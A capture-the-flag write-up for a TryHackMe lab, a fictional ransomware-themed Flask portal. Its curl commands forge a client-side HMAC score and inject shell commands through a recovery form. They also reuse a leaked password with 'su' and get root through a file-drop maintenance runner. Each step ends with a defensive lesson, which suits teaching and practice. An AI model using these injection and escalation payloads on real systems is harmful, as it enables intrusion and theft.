# Advent of Cyber 2026 — Side Quest 1: The Yeti's Ransom Portal

**Room:** https://tryhackme.com/room/sq1-the-unwinnable-game-se4d

![Attack chain overview](attack-chain.png)

## Overview

This room centers on a ransomware-themed web portal ("Cypher Creek Ransom Portal") guarding a vault behind a client-side minigame. The challenge chains together several common real-world weaknesses: trusting client-side logic, leaking secrets in shipped JavaScript, OS command injection, and unsafe automation running as root.

## Recon

An `nmap` scan revealed two open ports: SSH (22) and a Werkzeug/Flask web app on port 31337, titled "Cypher Creek Ransom Portal."

```bash
nmap -sC -sV -p- -T4 <TARGET>
```

---

## Flag 1 — Breaking the client-side scoreboard

The portal gates a `/vault` route behind a reaction-based "click the yeti" minigame.

Viewing the page's JavaScript (`game.js`) revealed that the final score and an HMAC-SHA256 signature were computed entirely in the browser before being POSTed to `/api/score`. The signing secret was hardcoded directly in the shipped JS.

```bash
curl -s http://<TARGET>:31337/static/game.js
```

**Finding:** `SCORE_SECRET = "yeti-loves-round-numbers"` — hardcoded client-side.

**Exploit:** forge an arbitrary score's signature locally:

```python
import hmac, hashlib
secret = b'yeti-loves-round-numbers'
score = '999'
sig = hmac.new(secret, score.encode(), hashlib.sha256).hexdigest()
```

Submit it directly, bypassing the game entirely:

```bash
curl -c cookies.txt -X POST http://<TARGET>:31337/api/score \
  -H "Content-Type: application/json" \
  -d '{"score": 999, "sig": "<computed signature>"}'
```

Response confirmed `"won": true`, and the session cookie granted access to:

```bash
curl -b cookies.txt http://<TARGET>:31337/vault
```

**Flag:** `THM{****_*****_****_*********}`

**Lesson:** never trust client-side computed values for anything security-relevant.

---

## Flag 2 — Command injection in the recovery feature

The vault exposed a "file recovery" form POSTing a household name to `/api/recover`.

```bash
curl -s -b cookies.txt http://<TARGET>:31337/static/vault.js
```

Testing a normal value first confirmed a backend process ran based on our input. Injecting shell metacharacters confirmed command execution:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; id"
```

Response included `uid=1001(relay) ...` — confirming unsanitized shell execution as the `relay` user.

Read the user flag:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; cat /home/relay/user.txt"
```

**Flag:** `THM{***_******_*****_**_**_*****}`

**Lesson:** never interpolate user input into shell commands.

---

## Flag 3 — Credential leakage via shipped source

Reading `relay`'s bash history pointed to `/opt/cypher-stream`, containing `keygen.py` and a leftover `flag_enum.txt`:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; cat /opt/cypher-stream/flag_enum.txt"
```

**Flag:** `THM{***_***_***_******_**_***_*******}`

`keygen.py`'s comments revealed it derives the `operator` account's password from the hostname plus a hardcoded salt. Running it directly leaked the current password:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; python3 /opt/cypher-stream/keygen.py"
```

**Lesson:** a deterministic secret is only safe until the derivation logic (and its salt) leaks.

---

## Flag 4 — Privilege escalation to operator

SSH login as `operator` failed (`Permission denied (publickey)` — key-only auth). Instead, the password was used via the existing command injection shell:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; echo <password> | su operator -c \"id\""
```

Confirmed `uid=1002(operator) ...`. Reading `operator.txt` in the home directory:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; echo <password> | su operator -c \"cat /home/operator/operator.txt\""
```

**Flag:** `THM{****_******_****_****}`

---

## Flag 5 — Root via unsafe maintenance automation

`operator`'s README explained that since the account has no `sudo` rights, any task needing root should be dropped into a `maintenance/` folder, which gets "picked up and actioned" automatically.

Reading the root-owned runner script (`relay-maintenance-runner.py`) confirmed: a root process polls that folder and executes any file owned by `operator` via `bash`, then deletes it — with zero validation.

**Exploit:** drop a script that copies root's flag somewhere readable:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; echo <password> | su operator -c \"echo 'cat /root/root.txt > /tmp/root_flag.txt; chmod 644 /tmp/root_flag.txt' > /home/operator/maintenance/task.sh; chmod +x /home/operator/maintenance/task.sh\""
```

Wait for the runner to pick it up, then read the result:

```bash
curl -s -b cookies.txt -X POST http://<TARGET>:31337/api/recover \
  -H "Content-Type: application/x-www-form-urlencoded" \
  --data-urlencode "household=creekside_inn; sleep 6; cat /tmp/root_flag.txt"
```

**Flag:** `THM{***_****_*******_***_****}`

**Lesson:** any mechanism where a lower-privileged user can place a file a root process later executes is equivalent to handing that user root.

---

## Summary

Client-side trust bypass → command injection → credential leakage from source → lateral privilege escalation → insecure root automation → full compromise.

## Key takeaways

- Never trust values computed or signed client-side.
- Sanitize or avoid shell interpolation entirely; prefer safe subprocess APIs.
- Secrets embedded in "internal" scripts are still secrets.
- Any file-drop-then-root-execute pattern is a privilege escalation vector.
